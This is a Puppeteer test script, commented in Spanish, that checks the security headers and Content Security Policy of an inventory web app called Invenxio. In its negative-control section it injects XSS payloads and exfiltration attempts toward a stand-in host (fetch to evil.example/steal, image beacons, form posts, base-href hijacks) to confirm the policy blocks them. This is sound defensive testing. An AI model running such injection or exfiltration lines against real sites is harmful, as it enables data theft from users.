import chromium from "@sparticuz/chromium";
import puppeteer from "puppeteer-core";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { startServer, startAttacker } from "./server.mjs";

import { build } from "esbuild";
import { fileURLToPath } from "node:url";
const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, "../..");
const VERCEL_JSON = process.env.VERCEL_JSON || path.join(ROOT, "vercel.json");
const DIST = process.env.DIST || path.join(ROOT, "dist");
if (!fs.existsSync(path.join(DIST, "index.html"))) { console.error(`No hay build en ${DIST}. Ejecuta primero: npm run build`); process.exit(2); }

// Directorio público de la prueba = tu build + páginas de apoyo + un bundle con el código REAL de la app
// (recibo, PDF, Excel, códigos de barras) para ejercitarlo bajo la CSP.
const PUBLIC = fs.mkdtempSync(path.join(os.tmpdir(), "invenxio-csp-"));
fs.cpSync(DIST, PUBLIC, { recursive: true });
fs.writeFileSync(path.join(PUBLIC, "__test.html"), '<!doctype html><html><head><meta charset="utf-8"><title>csp test</title></head><body><div id="root"></div><script type="module" src="/test/csp-entry.js"></script></body></html>');
fs.writeFileSync(path.join(PUBLIC, "__eval_probe.js"), 'try { eval("1+1"); window.__eval = "EJECUTADO"; } catch (e) { window.__eval = "blocked:" + e.name; }\ntry { new Function("return 1")(); window.__fn = "EJECUTADO"; } catch (e) { window.__fn = "blocked:" + e.name; }\nwindow.__probeDone = true;\n');
await build({ entryPoints: [path.join(HERE, "csp-entry.js")], bundle: true, format: "esm", splitting: true, platform: "browser", outdir: path.join(PUBLIC, "test"), logLevel: "error", define: { "process.env.NODE_ENV": '"production"', "import.meta.env": "{}" } });
const MAIN = 4601, ATT = 4602, MAIN_PP = 4603;
const BASE = `https://localhost:${MAIN}`;
const results = [];
const check = (name, ok, extra = "") => { results.push(ok); console.log(`${ok ? "PASS" : "FAIL"}  ${name}${extra ? "  → " + extra : ""}`); };

const srvMain = await startServer({ port: MAIN, vercelJson: VERCEL_JSON, publicDir: PUBLIC });
const srvPP = await startServer({ port: MAIN_PP, vercelJson: VERCEL_JSON, publicDir: PUBLIC, override: { "Permissions-Policy": "camera=()" } });
const srvAtt = await startAttacker({ port: ATT, victim: `${BASE}/` });

const exe = await chromium.executablePath();
const browser = await puppeteer.launch({
  executablePath: exe, headless: "shell",
  args: ["--no-sandbox", "--disable-gpu", "--disable-dev-shm-usage", "--ignore-certificate-errors", "--use-fake-device-for-media-stream", "--use-fake-ui-for-media-stream", "--disable-features=HttpsFirstBalancedModeAutoEnable"],
});
const dl = fs.mkdtempSync(path.join(os.tmpdir(), "dl-"));

async function newPage({ intercept } = {}) {
  const page = await browser.newPage();
  const cdp = await page.createCDPSession();
  await cdp.send("Browser.setDownloadBehavior", { behavior: "allow", downloadPath: dl });
  page.viol = [];
  page.on("console", (m) => { const t = m.text(); if (/Content Security Policy|Refused to|violates the following/i.test(t)) page.viol.push(t.slice(0, 190)); });
  if (intercept) {
    await page.setRequestInterception(true);
    page.on("request", (r) => intercept(r) || r.continue());
  }
  return page;
}
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const takeViol = (page) => page.viol.splice(0);

// ───────────────────────── T0 · cabeceras ─────────────────────────
console.log("\n══ T0 · Cabeceras de respuesta ══");
{
  const page = await newPage();
  const resp = await page.goto(`${BASE}/`, { waitUntil: "networkidle2" });
  const h = resp.headers();
  for (const k of ["content-security-policy", "strict-transport-security", "x-content-type-options", "x-frame-options", "referrer-policy", "permissions-policy"]) check(`/ trae ${k}`, !!h[k]);
  const api = await page.goto(`${BASE}/api/culqi-charge`, { waitUntil: "load" });
  check("/api/* trae Cache-Control: no-store", api.headers()["cache-control"] === "no-store", api.headers()["cache-control"]);
  const csp = h["content-security-policy"];
  check("CSP sin 'unsafe-eval'", !/unsafe-eval/.test(csp));
  check("script-src sin 'unsafe-inline'", !/script-src[^;]*unsafe-inline/.test(csp));
  await page.close();
}

// ───────────────────────── T1 · la app arranca bajo la CSP ─────────────────────────
console.log("\n══ T1 · La app compilada arranca sin violaciones ══");
{
  const page = await newPage();
  const errs = []; page.on("pageerror", (e) => errs.push(String(e).slice(0, 150)));
  await page.goto(`${BASE}/`, { waitUntil: "networkidle2" });
  await sleep(1500);
  const txt = await page.$eval("#root", (e) => e.innerText.replace(/\s+/g, " ").slice(0, 90));
  check("la UI se renderiza (login)", txt.length > 10, JSON.stringify(txt));
  check("0 violaciones de CSP al arrancar", takeViol(page).length === 0, JSON.stringify(page.viol));
  check("sin errores JS de página", errs.length === 0, errs.join(" | "));

  console.log("\n══ T2 · La CSP bloquea lo malicioso (controles negativos) ══");
  const probe = async (name, js, expectRe) => {
    takeViol(page);
    const out = await page.evaluate(js);
    await sleep(350);
    const v = takeViol(page);
    check(name, v.some((x) => expectRe.test(x)) || out === "blocked", (v[0] || String(out)).slice(0, 110));
  };
  await probe("script en línea inyectado (XSS clásico)", `(()=>{const s=document.createElement('script');s.textContent='window.__pwn=1';document.head.appendChild(s);return window.__pwn?'EJECUTADO':'blocked'})()`, /inline script/i);
  {
    // eval / new Function desde un script REAL de la página (page.evaluate usa el protocolo de depuración, que está exento de CSP)
    await page.evaluate(`new Promise((res)=>{const s=document.createElement('script');s.src='/__eval_probe.js';s.onload=res;document.head.appendChild(s)})`);
    const r = await page.evaluate("({e:window.__eval,f:window.__fn})");
    check("eval() desde un script de la página", /^blocked/.test(r.e), r.e);
    check("new Function() desde un script de la página", /^blocked/.test(r.f), r.f);
    takeViol(page);
  }
  await probe("script externo (evil.example)", `(()=>{const s=document.createElement('script');s.src='https://evil.example/x.js';document.head.appendChild(s);return 'sent'})()`, /script-src|script/i);
  await probe("script de dominio parecido (culqi.com.evil.example)", `(()=>{const s=document.createElement('script');s.src='https://culqi.com.evil.example/x.js';document.head.appendChild(s);return 'sent'})()`, /script-src|script/i);
  await probe("script de dominio parecido (evilculqi.com)", `(()=>{const s=document.createElement('script');s.src='https://evilculqi.com/x.js';document.head.appendChild(s);return 'sent'})()`, /script-src|script/i);
  await probe("exfiltración por fetch a evil.example", `fetch('https://evil.example/steal?c=1').then(()=>'EJECUTADO').catch(()=>'blocked')`, /connect-src|Refused to connect/i);
  await probe("exfiltración por <img> a evil.example", `(()=>{new Image().src='https://evil.example/p.png?c=1';return 'sent'})()`, /img-src|image/i);
  await probe("iframe a evil.example", `(()=>{const f=document.createElement('iframe');f.src='https://evil.example/';document.body.appendChild(f);return 'sent'})()`, /frame-src|frame/i);
  await probe("<base href> externo (secuestro de rutas)", `(()=>{const b=document.createElement('base');b.href='https://evil.example/';document.head.appendChild(b);return 'sent'})()`, /base-uri|base/i);
  await probe("formulario hacia evil.example", `(()=>{const f=document.createElement('form');f.action='https://evil.example/login';f.method='post';document.body.appendChild(f);f.requestSubmit?f.requestSubmit():f.submit();return 'sent'})()`, /form-action|form/i);
  await page.close();
}

// ───────────────────────── T3 · librerías y código REAL de la app ─────────────────────────
console.log("\n══ T3 · Código real de la app bajo la CSP (PDF, Excel, códigos de barras, workers, recibo) ══");
{
  const page = await newPage();
  await page.goto(`${BASE}/__test.html`, { waitUntil: "networkidle2" });
  await page.waitForFunction("window.__ready === true", { timeout: 15000 });
  check("módulos de la app y librerías cargan", true, `zxing=${await page.evaluate("window.__app.zxing")}`);
  check("0 violaciones al cargar", takeViol(page).length === 0, JSON.stringify(page.viol));

  const before = new Set(fs.readdirSync(dl));
  const okPdf = await page.evaluate(`window.__app.generateInvoicePDF({billing:{razonSocial:'ACME SAC',ruc:'20123456789',serie:'F001'},items:[{name:'Galleta',qty:2,unitPrice:2.5,total:5}],total:5,invoiceNumber:7,partyName:'Cliente'})`);
  await sleep(1200);
  const pdf = fs.readdirSync(dl).filter((f) => !before.has(f) && f.endsWith(".pdf"))[0];
  const pdfHead = pdf ? fs.readFileSync(path.join(dl, pdf)).subarray(0, 5).toString() : "";
  check("generateInvoicePDF descarga un PDF válido", okPdf === true && pdfHead === "%PDF-", `${pdf} (${pdf ? fs.statSync(path.join(dl, pdf)).size : 0} bytes)`);

  await page.evaluate(`window.__app.exportToExcel([{Producto:'Galleta',Stock:10}],'inventario','Hoja')`);
  await sleep(1200);
  const xl = fs.readdirSync(dl).filter((f) => f.endsWith(".xlsx"))[0];
  const xlHead = xl ? fs.readFileSync(path.join(dl, xl)).subarray(0, 2).toString() : "";
  check("exportToExcel descarga un .xlsx válido (zip 'PK')", xlHead === "PK", `${xl} (${xl ? fs.statSync(path.join(dl, xl)).size : 0} bytes)`);

  const bc = await page.evaluate(`(()=>{const c=document.createElement('canvas');window.__app.JsBarcode(c,'123456789012',{format:'CODE128'});return c.toDataURL('image/png').slice(0,22)})()`);
  check("JsBarcode → canvas → data:image/png", bc.startsWith("data:image/png"), bc);
  const wk = await page.evaluate(`new Promise((res)=>{try{const w=new Worker(URL.createObjectURL(new Blob(['postMessage("ok")'],{type:'text/javascript'})));w.onmessage=e=>res(e.data);w.onerror=()=>res('error')}catch(e){res('throw:'+e.name)}})`);
  check("Worker desde blob: (jsPDF/xlsx/supabase)", wk === "ok", wk);

  takeViol(page);
  // Observa el iframe del recibo: cuenta print() y captura su contenido en cuanto carga
  // (en headless print() vuelve al instante y el código retira el iframe 1 s después).
  await page.evaluate(`(()=>{
    window.__printCalls=0; window.__recText=null;
    // Proxy sobre iframe.contentWindow (solo el iframe oculto del recibo): cuenta print() sin tocar lo demás.
    const desc=Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype,'contentWindow');
    Object.defineProperty(HTMLIFrameElement.prototype,'contentWindow',{configurable:true,get(){
      const w=desc.get.call(this);
      if(!w||!this.hasAttribute('aria-hidden')) return w;
      return new Proxy(w,{get(t,k){ if(k==='print') return ()=>{window.__printCalls++}; const v=t[k]; return typeof v==='function'?v.bind(t):v; }});
    }});
    new MutationObserver((muts)=>{for(const m of muts)for(const n of m.addedNodes){
      if(n.tagName==='IFRAME'&&n.getAttribute('aria-hidden')){
        n.addEventListener('load',()=>{ window.__recText=n.contentDocument.body.innerText.replace(/\\s+/g,' ').slice(0,70); });
      }}}).observe(document.body,{childList:true});
  })()`);
  const printed = await page.evaluate(`window.__app.printThermalReceipt({billing:{serie:'F001'},items:[{name:'Galleta',qty:2,unitPrice:2.5,total:5}],total:5,invoiceNumber:3,partyName:'Cliente',operationType:'venta'})`);
  await sleep(1500);
  const recText = await page.evaluate("window.__recText");
  const calls = await page.evaluate("window.__printCalls");
  check("recibo térmico: printThermalReceipt() devuelve true", printed === true);
  check("recibo térmico: el iframe srcdoc se renderiza bajo la CSP", /Galleta|Gracias|F001/i.test(recText || ""), JSON.stringify(recText));
  check("recibo térmico: sin violaciones de CSP", takeViol(page).length === 0, JSON.stringify(page.viol));
  check("recibo térmico: print() SÍ se dispara (lo hace iframe.onload, no un script en línea)", calls >= 1, `print() llamado ${calls} vez/veces`);

  takeViol(page);
  const old = await page.evaluate(`new Promise((res)=>{const f=document.createElement('iframe');f.srcdoc='<body>recibo<script>window.__ranInline=1<\\/script></body>';f.onload=()=>res(f.contentWindow.__ranInline?'EJECUTADO':'bloqueado');document.body.appendChild(f)})`);
  await sleep(300);
  check("[por qué se quitó] el <script> en línea del recibo viejo SÍ queda bloqueado", old === "bloqueado" && takeViol(page).some((x) => /inline script/i.test(x)), old);
  await page.close();
}

// ───────────────────────── T4 · Permissions-Policy ─────────────────────────
console.log("\n══ T4 · Permissions-Policy: cámara, USB y Bluetooth siguen funcionando ══");
{
  const page = await newPage();
  await page.goto(`${BASE}/`, { waitUntil: "load" });
  const feats = await page.evaluate(`(()=>{const p=document.permissionsPolicy||document.featurePolicy;const o={};for(const f of ['camera','usb','bluetooth','microphone','geolocation'])o[f]=p.allowsFeature(f);return o})()`);
  check("camera permitida (escáner de BarcodeUI)", feats.camera === true);
  check("usb permitida (DeviceSettingsModal)", feats.usb === true);
  const ppHeader = (await (await page.goto(`${BASE}/`)).headers())["permissions-policy"];
  check("bluetooth NO restringida (su valor por defecto es 'self'; DeviceSettingsModal)", !/bluetooth=\(\)/.test(ppHeader) && !page.viol.some((v) => /bluetooth/i.test(v)), ppHeader.includes("bluetooth") ? "mencionada" : "no mencionada (default)");
  check("microphone bloqueada", feats.microphone === false);
  check("geolocation bloqueada", feats.geolocation === false);
  const gum = await page.evaluate(`navigator.mediaDevices.getUserMedia({video:true}).then(s=>{s.getTracks().forEach(t=>t.stop());return 'ok'}).catch(e=>e.name)`);
  check("getUserMedia({video}) funciona con nuestra política", gum === "ok", gum);
  await page.close();
  const page2 = await newPage();
  await page2.goto(`https://localhost:${MAIN_PP}/`, { waitUntil: "load" });
  const gum2 = await page2.evaluate(`navigator.mediaDevices.getUserMedia({video:true}).then(()=>'ok').catch(e=>e.name)`);
  check("[control] con 'camera=()' el escáner se rompería (NotAllowedError)", gum2 === "NotAllowedError", gum2);
  await page2.close();
}

// ───────────────────────── T5 · Culqi (simulado) ─────────────────────────
console.log("\n══ T5 · Dominios de Culqi permitidos (stub local: Culqi real no es alcanzable desde el sandbox) ══");
{
  const stub = `
    window.Culqi = { open(){}, close(){}, settings(){}, options(){} };
    const L=document.createElement('link');L.rel='stylesheet';L.href='https://checkout.culqi.com/static/c.css';document.head.appendChild(L);
    const F=document.createElement('iframe');F.src='https://checkout.culqi.com/modal';F.id='culqi-frame';document.body.appendChild(F);
    const I=new Image();I.src='https://static.culqi.com/v2/logo.png';
    window.__culqi={};
    fetch('https://secure.culqi.com/v2/tokens',{method:'POST',body:'{}'}).then(r=>{window.__culqi.fetch=r.status}).catch(e=>{window.__culqi.fetch='ERR '+e.message});
    window.__culqi.script=true;`;
  const page = await newPage({
    intercept: (r) => {
      const u = new URL(r.url());
      if (!u.hostname.endsWith("culqi.com")) return false;
      if (u.pathname === "/js/v4") { r.respond({ status: 200, contentType: "text/javascript", headers: { "access-control-allow-origin": "*" }, body: stub }); return true; }
      r.respond({ status: 200, contentType: u.pathname.endsWith(".css") ? "text/css" : u.pathname.endsWith(".png") ? "image/png" : "text/html", headers: { "access-control-allow-origin": "*" }, body: u.pathname.endsWith(".png") ? "" : "ok" });
      return true;
    },
  });
  await page.goto(`${BASE}/__test.html`, { waitUntil: "networkidle2" });
  takeViol(page);
  // mismo mecanismo que PaywallScreen.loadCulqiScript
  await page.evaluate(`new Promise((res,rej)=>{const s=document.createElement('script');s.src='https://checkout.culqi.com/js/v4';s.onload=res;s.onerror=()=>rej(new Error('blocked'));document.body.appendChild(s)})`);
  await sleep(1200);
  const st = await page.evaluate(`({script:window.__culqi&&window.__culqi.script, fetch:window.__culqi&&window.__culqi.fetch, frame:!!document.getElementById('culqi-frame')})`);
  check("script checkout.culqi.com/js/v4 se carga y ejecuta", st.script === true);
  check("connect-src permite secure.culqi.com", st.fetch === 200, String(st.fetch));
  check("frame-src permite checkout.culqi.com", st.frame === true);
  check("0 violaciones con el flujo de Culqi simulado", takeViol(page).length === 0, JSON.stringify(page.viol));
  await page.close();
}

// ───────────────────────── T6 · clickjacking ─────────────────────────
console.log("\n══ T6 · Clickjacking: la app no se puede embeber en otro sitio ══");
{
  const page = await newPage();
  await page.goto(`https://localhost:${ATT}/`, { waitUntil: "networkidle2" });
  await sleep(1200);
  const frames = page.frames().filter((f) => f !== page.mainFrame());
  const child = frames[0];
  const url = child ? child.url() : "(sin frame)";
  const inner = child ? await child.evaluate("document.body ? document.body.innerText.slice(0,40) : ''").catch(() => "(inaccesible)") : "";
  check("el iframe del atacante NO muestra la app", !/Invenxio|Iniciar|Correo/i.test(inner) && (url.startsWith("chrome-error") || inner === "" || /inaccesible/.test(inner)), `url=${url}`);
  await page.close();
}

await browser.close(); srvMain.close(); srvPP.close(); srvAtt.close();
const failed = results.filter((x) => !x).length;
console.log(`\n══ RESUMEN: ${results.length - failed}/${results.length} comprobaciones OK${failed ? `, ${failed} FALLAN` : ""} ══`);
process.exit(failed ? 1 : 0);
